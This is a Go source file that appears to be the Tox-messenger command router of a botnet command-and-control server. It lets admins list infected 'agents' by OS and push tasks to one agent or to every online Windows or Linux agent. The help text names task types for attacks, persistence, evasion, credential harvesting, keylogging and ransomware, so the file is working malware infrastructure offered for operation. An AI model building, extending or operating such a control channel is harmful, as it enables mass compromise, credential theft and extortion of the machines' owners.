package toxnet

import (
	"context"
	"crypto/rand"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"sort"
	"strconv"
	"strings"
	"sync/atomic"
	"time"
	"unicode"

	"atomic-lab/internal/store"
)

const helpText = `Atomic-Lab Tox control (admin only; readonly admins: help, stats, list, tasks)
help
stats - online count and OS breakdown
list - agent id, OS/arch, version, online state
exec <agent-id> <task-type> [json-payload-or-k=v...]
mass <task-type> [json-payload] - all online agents
masslinux <task-type> [json-payload]
masswin <task-type> [json-payload]
cancel <task-id>
tasks [limit] - recent tasks (default 20)
Envelope: {"id":"unique-id","cmd":"..."} (replay-protected)
Mutating commands exec/mass/masslinux/masswin/cancel require a non-empty envelope id when require_envelope_id is enabled
Roles: admins may read and mutate; readonly_admins may only help/stats/list/tasks
Task types: noop, ping, telemetry, local_privesc_check, update, attack, persist_*, evasion_*, harvest_credentials, keylog_*, ransom_*`

var terminalTaskStates = map[string]bool{
	"succeeded":       true,
	"failed":          true,
	"cancelled":       true,
	"expired":         true,
	"needs_reconcile": true,
}

var fallbackTaskSeq atomic.Uint64

// HandleMessage authenticates one Tox message and returns the reply text. ok is
// false when no reply can be sent (invalid sender or a cancelled context). An
// error is returned only for those non-reply cases; command and store failures
// are rendered into the reply and logged.
func (r *Router) HandleMessage(ctx context.Context, sender, message string) (reply string, ok bool, err error) {
	key, valid := decodeToxKey(sender)
	if !valid {
		r.logger.Warn("toxnet: message dropped", "outcome", "invalid_sender")
		return "", false, ErrInvalidSender
	}
	senderHex := hex.EncodeToString(key[:])

	if len(r.adminKeys) == 0 && len(r.readonlyKeys) == 0 {
		r.logger.Info("toxnet: command denied", "sender", senderHex, "outcome", "denied", "reason", "no_admins")
		r.recordAudit(ctx, senderHex, "tox.command", "", "denied", "", "reason=no_admins")
		return FitReply("error: denied: no admin public keys are configured; all commands are denied", r.maxReplyBytes), true, nil
	}
	role := r.roleFor(key)
	if role == roleNone {
		r.logger.Info("toxnet: command denied", "sender", senderHex, "outcome", "denied", "reason", "not_admin")
		r.recordAudit(ctx, senderHex, "tox.command", "", "denied", "", "reason=not_admin")
		return FitReply("error: denied: sender is not an authorized admin", r.maxReplyBytes), true, nil
	}

	now := r.now()
	// Rate limiting runs before parsing and replay so every authenticated
	// message (including malformed or duplicate ones) consumes a token.
	if allowed, retry := r.limiter.allow(key, now); !allowed {
		retryText := retry.String()
		r.logger.Info("toxnet: command rate limited", "sender", senderHex, "role", role.String(), "outcome", "rate_limited", "reason", "rate_limit", "retry_after", retryText)
		r.recordAudit(ctx, senderHex, "tox.command", "", "rate_limited", "", "role="+role.String()+" reason=rate_limit retry_after="+retryText)
		return FitReply("error: rate limit exceeded, retry in "+retryText, r.maxReplyBytes), true, nil
	}

	cmd, perr := r.parseCommand(message)
	if perr != nil {
		r.logger.Info("toxnet: command rejected", "sender", senderHex, "role", role.String(), "outcome", "invalid", "reason", "invalid_command")
		r.recordAudit(ctx, senderHex, "tox.command", "", "rejected", "", "role="+role.String()+" reason=invalid_command")
		return FitReply("error: "+perr.Error(), r.maxReplyBytes), true, nil
	}

	if role == roleReadOnly && !isReadOnlyCommand(cmd.name) {
		r.logger.Info("toxnet: command denied", "sender", senderHex, "role", "readonly", "command", cmd.name, "outcome", "denied", "reason", "readonly_denied")
		r.recordAudit(ctx, senderHex, "tox.command", "", "denied", cmd.envelopeID, "role=readonly reason=readonly_denied command="+cmd.name)
		return FitReply("error: denied: read-only admin may only run help, stats, list, tasks; "+cmd.name+" requires a full admin", r.maxReplyBytes), true, nil
	}

	if r.requireEnvelopeID && isMutatingCommand(cmd.name) && cmd.envelopeID == "" {
		r.logger.Info("toxnet: command rejected", "sender", senderHex, "role", role.String(), "command", cmd.name, "outcome", "invalid", "reason", "envelope_id_required")
		r.recordAudit(ctx, senderHex, "tox.command", "", "rejected", "", "role="+role.String()+" reason=envelope_id_required command="+cmd.name)
		return FitReply("error: "+cmd.name+` requires an envelope with a non-empty id: {"id":"...","cmd":"..."}`, r.maxReplyBytes), true, nil
	}

	replayKey, window := r.replayKey(cmd, senderHex, message)
	if !r.replay.Begin(replayKey, window, now) {
		r.logger.Info("toxnet: command suppressed", "sender", senderHex, "command", cmd.name, "outcome", "duplicate")
		r.recordAudit(ctx, senderHex, "tox.command", "", "duplicate", cmd.envelopeID, "role="+role.String()+" command="+cmd.name+" reason=replay")
		return FitReply("error: duplicate command suppressed (replay protection)", r.maxReplyBytes), true, nil
	}

	reply, xerr := r.execute(ctx, senderHex, cmd, now)
	if xerr != nil {
		if ctx.Err() != nil || errors.Is(xerr, context.Canceled) || errors.Is(xerr, context.DeadlineExceeded) {
			r.logger.Debug("toxnet: command cancelled", "sender", senderHex, "command", cmd.name)
			return "", false, xerr
		}
		r.logger.Error("toxnet: command failed", "sender", senderHex, "command", cmd.name, "err", xerr)
		r.recordAudit(ctx, senderHex, "tox.command", auditTarget(cmd, ""), "error", cmd.envelopeID, "role="+role.String()+" command="+cmd.name+" task_type="+cmd.taskType)
		return FitReply("error: internal store operation failed", r.maxReplyBytes), true, nil
	}
	result := "ok"
	if strings.HasPrefix(reply, "error:") {
		result = "rejected"
	}
	detail := "role=" + role.String() + " command=" + cmd.name
	if cmd.taskType != "" {
		detail += " task_type=" + cmd.taskType
	}
	r.recordAudit(ctx, senderHex, "tox.command", auditTarget(cmd, reply), result, cmd.envelopeID, detail)
	if cmd.name == "help" || cmd.name == "stats" || cmd.name == "list" || cmd.name == "tasks" {
		r.logger.Debug("toxnet: command handled", "sender", senderHex, "command", cmd.name, "outcome", "ok")
	}
	return FitReply(reply, r.maxReplyBytes), true, nil
}

func isReadOnlyCommand(name string) bool {
	switch name {
	case "help", "stats", "list", "tasks":
		return true
	}
	return false
}

func isMutatingCommand(name string) bool {
	switch name {
	case "exec", "mass", "masslinux", "masswin", "cancel":
		return true
	}
	return false
}

// auditor is the optional audit sink implemented by *store.Store. Keeping it
// optional lets the unit tests use a small fake store without an audit table.
type auditor interface {
	AppendAudit(ctx context.Context, e store.AuditEntry) error
}

func (r *Router) recordAudit(ctx context.Context, senderHex, action, target, result, requestID, detail string) {
	sink, ok := r.store.(auditor)
	if !ok {
		return
	}
	err := sink.AppendAudit(ctx, store.AuditEntry{
		Actor: "tox:" + senderHex, ActorType: "tox", Action: action,
		Target: target, Result: result, RequestID: requestID, Detail: detail,
	})
	if err != nil {
		r.logger.Warn("toxnet: audit write failed", "sender", senderHex, "action", action, "err", err)
	}
}

// auditTarget extracts the task id from a queued reply so audit rows can be
// correlated with tasks without storing payload bodies.
func auditTarget(cmd *command, reply string) string {
	if cmd == nil {
		return ""
	}
	if cmd.taskID != "" {
		return cmd.taskID
	}
	if strings.HasPrefix(reply, "queued task ") {
		fields := strings.Fields(reply)
		if len(fields) >= 3 {
			return fields[2]
		}
	}
	return cmd.agentID
}

// replayKey selects the stronger envelope-id cache when an id was supplied;
// otherwise it suppresses an exact (sender, text) repeat for the plain window.
func (r *Router) replayKey(cmd *command, senderHex, raw string) (string, time.Duration) {
	if cmd.envelopeID != "" {
		return "id\x00" + senderHex + "\x00" + cmd.envelopeID, r.replayTTL
	}
	return "text\x00" + senderHex + "\x00" + raw, r.plainWindow
}

func (r *Router) execute(ctx context.Context, senderHex string, cmd *command, now time.Time) (string, error) {
	switch cmd.name {
	case "help":
		return helpText, nil
	case "stats":
		return r.handleStats(ctx)
	case "list":
		return r.handleList(ctx)
	case "exec":
		return r.handleExec(ctx, senderHex, cmd, now)
	case "mass", "masslinux", "masswin":
		return r.handleMass(ctx, senderHex, cmd, now)
	case "cancel":
		return r.handleCancel(ctx, senderHex, cmd, now)
	case "tasks":
		return r.handleTasks(ctx, cmd, now)
	default:
		return "", errors.New("unhandled command")
	}
}

func (r *Router) handleStats(ctx context.Context) (string, error) {
	agents, err := r.store.ListAgents(ctx, maxAgentsListed)
	if err != nil {
		return "", fmt.Errorf("list agents for stats: %w", err)
	}
	online := 0
	counts := make(map[string]int)
	for _, ag := range agents {
		if !agentOnline(ag) {
			continue
		}
		online++
		osName := strings.ToLower(strings.TrimSpace(ag.OS))
		if osName == "" {
			osName = "unknown"
		}
		osName = displayField(osName, "unknown", 24)
		counts[osName]++
	}
	keys := make([]string, 0, len(counts))
	for k := range counts {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	parts := make([]string, 0, len(keys))
	for _, k := range keys {
		parts = append(parts, fmt.Sprintf("%s=%d", k, counts[k]))
	}
	osLine := "none"
	if len(parts) > 0 {
		osLine = strings.Join(parts, ", ")
	}
	return fmt.Sprintf("online: %d\ntotal: %d\nos: %s", online, len(agents), osLine), nil
}

func (r *Router) handleList(ctx context.Context) (string, error) {
	agents, err := r.store.ListAgents(ctx, maxAgentsListed)
	if err != nil {
		return "", fmt.Errorf("list agents: %w", err)
	}
	shown := len(agents)
	if shown > maxListedAgents {
		shown = maxListedAgents
	}
	var b strings.Builder
	fmt.Fprintf(&b, "agents: %d shown / %d known\n", shown, len(agents))
	for i := 0; i < shown; i++ {
		ag := agents[i]
		osName := displayField(ag.OS, "unknown", 24)
		arch := displayField(ag.Arch, "unknown", 24)
		ver := displayField(ag.AgentVersion, "unknown", 40)
		fmt.Fprintf(&b, "%s | %s/%s | ver=%s | %s\n",
			displayField(ag.AgentID, "?", 80), osName, arch, ver, onlineLabel(ag))
	}
	if len(agents) > shown {
		fmt.Fprintf(&b, "... %d more agents omitted\n", len(agents)-shown)
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

func (r *Router) handleTasks(ctx context.Context, cmd *command, now time.Time) (string, error) {
	if rq, ok := r.store.(taskRequeuer); ok {
		_ = rq.RequeueExpiredTaskAssignments(ctx, now.Unix())
	}
	tasks, err := r.store.ListTasks(ctx, cmd.taskLimit)
	if err != nil {
		return "", fmt.Errorf("list tasks: %w", err)
	}
	var b strings.Builder
	fmt.Fprintf(&b, "tasks: %d (limit %d)\n", len(tasks), cmd.taskLimit)
	for _, t := range tasks {
		fmt.Fprintf(&b, "%s | %s | %s | created=%d | attempts=%d\n",
			displayField(t.ID, "?", 80), displayField(t.Type, "?", 40),
			displayField(t.State, "?", 24), t.CreatedAt, t.Attempts)
	}
	return strings.TrimRight(b.String(), "\n"), nil
}

func (r *Router) handleExec(ctx context.Context, senderHex string, cmd *command, now time.Time) (string, error) {
	ag, err := r.store.GetAgent(ctx, cmd.agentID)
	if errors.Is(err, store.ErrNotFound) {
		return fmt.Sprintf("error: agent %s not found", displayField(cmd.agentID, "?", 80)), nil
	}
	if err != nil {
		return "", fmt.Errorf("get agent %s: %w", cmd.agentID, err)
	}
	if ag == nil {
		return fmt.Sprintf("error: agent %s not found", displayField(cmd.agentID, "?", 80)), nil
	}
	if !agentSupportsTask(*ag, cmd.taskType) {
		return fmt.Sprintf("error: agent %s does not advertise support for task type %s",
			displayField(cmd.agentID, "?", 80), cmd.taskType), nil
	}
	return r.createTask(ctx, senderHex, cmd, []string{cmd.agentID}, cmd.agentID, now)
}

func (r *Router) handleMass(ctx context.Context, senderHex string, cmd *command, now time.Time) (string, error) {
	agents, err := r.store.ListAgents(ctx, maxAgentsListed)
	if err != nil {
		return "", fmt.Errorf("list agents for %s: %w", cmd.name, err)
	}
	matching := 0
	unsupported := 0
	var targets []string
	for _, ag := range agents {
		if !agentOnline(ag) {
			continue
		}
		if cmd.osFilter != "" && !strings.EqualFold(strings.TrimSpace(ag.OS), cmd.osFilter) {
			continue
		}
		matching++
		if strings.TrimSpace(ag.AgentID) == "" {
			unsupported++
			continue
		}
		// Match the API's selector=all rule: empty caps are legacy-compatible;
		// a non-empty caps list must contain this exact task type.
		if !agentSupportsTask(ag, cmd.taskType) {
			unsupported++
			continue
		}
		targets = append(targets, ag.AgentID)
	}
	scope := "online"
	if cmd.osFilter != "" {
		scope = "online " + cmd.osFilter
	}
	if len(targets) == 0 {
		if matching == 0 {
			return fmt.Sprintf("error: no %s agents", scope), nil
		}
		return fmt.Sprintf("error: none of the %d %s agent(s) advertises support for task type %s",
			matching, scope, cmd.taskType), nil
	}
	if unsupported > 0 {
		r.logger.Debug("toxnet: mass dispatch filtered unsupported agents", "command", cmd.name, "task_type", cmd.taskType, "eligible", len(targets), "filtered", unsupported)
	}
	// Assignments are snapshotted for the selected agents. The selector is
	// "all" so cancelling this task can still broadcast a TaskCancel to every
	// live session, matching cmd/c2's API behaviour.
	return r.createTask(ctx, senderHex, cmd, targets, "all", now)
}

func (r *Router) handleCancel(ctx context.Context, senderHex string, cmd *command, now time.Time) (string, error) {
	if rq, ok := r.store.(taskRequeuer); ok {
		_ = rq.RequeueExpiredTaskAssignments(ctx, now.Unix())
	}
	t, err := r.store.GetTask(ctx, cmd.taskID)
	if errors.Is(err, store.ErrNotFound) {
		return fmt.Sprintf("error: task %s not found", displayField(cmd.taskID, "?", 80)), nil
	}
	if err != nil {
		return "", fmt.Errorf("get task %s: %w", cmd.taskID, err)
	}
	if t == nil {
		return fmt.Sprintf("error: task %s not found", displayField(cmd.taskID, "?", 80)), nil
	}
	if terminalTaskStates[t.State] {
		return fmt.Sprintf("error: task %s is already terminal (%s)", displayField(cmd.taskID, "?", 80), displayField(t.State, "?", 24)), nil
	}
	if err := r.store.CancelTaskAssignments(ctx, cmd.taskID, now.Unix()); err != nil {
		return "", fmt.Errorf("cancel task %s: %w", cmd.taskID, err)
	}
	note := ""
	if r.notifier != nil {
		if nerr := r.notifier.NotifyCancel(ctx, t); nerr != nil {
			r.logger.Warn("toxnet: live cancel notification failed", "sender", senderHex, "command", "cancel", "task_id", cmd.taskID, "err", nerr)
			note = "\nnote: live cancel notification failed; store state is cancelled"
		}
	}
	r.logger.Info("toxnet: task cancelled", "sender", senderHex, "command", "cancel", "task_id", cmd.taskID, "outcome", "ok")
	return fmt.Sprintf("cancelled task %s%s", cmd.taskID, note), nil
}

type taskRequeuer interface {
	RequeueExpiredTaskAssignments(ctx context.Context, now int64) error
}

func (r *Router) createTask(ctx context.Context, senderHex string, cmd *command, agentIDs []string, selector string, now time.Time) (string, error) {
	taskID := deriveTaskID(senderHex, cmd.envelopeID)
	idemKey := deriveIdempotencyKey(senderHex, cmd.envelopeID, cmd.text, now)
	payload := cmd.payload
	if len(payload) == 0 {
		payload = []byte("{}")
	}
	t := store.Task{
		ID:             taskID,
		Type:           cmd.taskType,
		Payload:        append([]byte(nil), payload...),
		Priority:       5,
		TargetSelector: selector,
		CreatedBy:      "tox:" + senderHex,
		ExpiresAt:      now.Add(r.taskTTL).Unix(),
		IdempotencyKey: idemKey,
	}
	created, err := r.store.CreateTaskWithAssignments(ctx, t, append([]string(nil), agentIDs...))
	if err != nil {
		// An envelope id gets a deterministic task id, so a replay after the
		// in-memory TTL still cannot create a second task.
		if cmd.envelopeID != "" && errors.Is(err, store.ErrConflict) {
			r.logger.Info("toxnet: duplicate command suppressed", "sender", senderHex, "command", cmd.name, "task_id", taskID, "outcome", "duplicate")
			return fmt.Sprintf("error: duplicate command: task %s already exists", taskID), nil
		}
		return "", fmt.Errorf("create task %s: %w", taskID, err)
	}
	if created == nil {
		created = &t
	} else if created.ID == "" {
		created.ID = taskID
	}

	pushFailed := false
	if r.notifier != nil {
		if nerr := r.notifier.NotifyTask(ctx, created, append([]string(nil), agentIDs...)); nerr != nil {
			r.logger.Warn("toxnet: live task notification failed; assignments remain queued", "sender", senderHex, "command", cmd.name, "task_id", created.ID, "err", nerr)
			pushFailed = true
		}
	}
	r.logger.Info("toxnet: task queued", "sender", senderHex, "command", cmd.name, "task_id", created.ID, "task_type", cmd.taskType, "targets", len(agentIDs), "idempotency_key", idemKey, "outcome", "ok")

	reply := formatQueued(cmd, created.ID, agentIDs, idemKey)
	if pushFailed {
		reply += "\nnote: live push incomplete; assignments will be leased on next poll"
	}
	return reply, nil
}

func formatQueued(cmd *command, taskID string, agentIDs []string, idemKey string) string {
	var b strings.Builder
	fmt.Fprintf(&b, "queued task %s\ntype: %s\ntargets: %d\n", taskID, cmd.taskType, len(agentIDs))
	if len(agentIDs) == 1 {
		fmt.Fprintf(&b, "target: %s\n", displayField(agentIDs[0], "?", 80))
	} else {
		limit := len(agentIDs)
		if limit > maxTargetsInReply {
			limit = maxTargetsInReply
		}
		shown := make([]string, 0, limit)
		for i := 0; i < limit; i++ {
			shown = append(shown, displayField(agentIDs[i], "?", 80))
		}
		fmt.Fprintf(&b, "targets: %s", strings.Join(shown, ", "))
		if len(agentIDs) > limit {
			fmt.Fprintf(&b, ", ... (+%d)", len(agentIDs)-limit)
		}
		b.WriteByte('\n')
	}
	fmt.Fprintf(&b, "idempotency_key: %s", idemKey)
	return b.String()
}

func deriveTaskID(senderHex, envelopeID string) string {
	if envelopeID == "" {
		b := make([]byte, 16)
		if _, err := rand.Read(b); err == nil {
			return "tox-" + hex.EncodeToString(b)
		}
		return fmt.Sprintf("tox-fallback-%d-%d", time.Now().UnixNano(), fallbackTaskSeq.Add(1))
	}
	sum := sha256.Sum256([]byte("toxnet-task-id-v1\x00" + senderHex + "\x00" + envelopeID))
	return "tox-" + hex.EncodeToString(sum[:16])
}

func deriveIdempotencyKey(senderHex, envelopeID, commandText string, now time.Time) string {
	h := sha256.New()
	if envelopeID != "" {
		h.Write([]byte("toxnet-idem-id-v1\x00"))
		h.Write([]byte(senderHex))
		h.Write([]byte{0})
		h.Write([]byte(envelopeID))
	} else {
		h.Write([]byte("toxnet-idem-cmd-v1\x00"))
		h.Write([]byte(senderHex))
		h.Write([]byte{0})
		h.Write([]byte(commandText))
		h.Write([]byte{0})
		h.Write([]byte(strconv.FormatInt(now.UTC().Truncate(time.Minute).Unix(), 10)))
	}
	return "tox-" + hex.EncodeToString(h.Sum(nil))
}

func agentOnline(ag store.Agent) bool {
	return strings.EqualFold(strings.TrimSpace(ag.State), "online")
}

func onlineLabel(ag store.Agent) string {
	if agentOnline(ag) {
		return "online"
	}
	return "offline"
}

// agentSupportsTask mirrors the API's capability rule: agents with no recorded
// HELLO.caps are treated as legacy-compatible; otherwise the exact task type
// must be advertised. The conservative type allowlist is enforced separately.
func agentSupportsTask(ag store.Agent, taskType string) bool {
	if len(ag.Caps) == 0 {
		return true
	}
	for _, c := range ag.Caps {
		if c == taskType {
			return true
		}
	}
	return false
}

func displayField(s, fallback string, maxRunes int) string {
	out := strings.TrimSpace(sanitizeDisplay(s, maxRunes))
	if out == "" {
		return fallback
	}
	return out
}

func sanitizeShort(s string, maxRunes int) string {
	return sanitizeDisplay(s, maxRunes)
}

func sanitizeDisplay(s string, maxRunes int) string {
	if maxRunes <= 0 {
		return ""
	}
	s = strings.ToValidUTF8(s, "\uFFFD")
	var b strings.Builder
	n := 0
	for _, r := range s {
		if n >= maxRunes {
			break
		}
		if unicode.IsControl(r) {
			r = '?'
		}
		b.WriteRune(r)
		n++
	}
	return b.String()
}
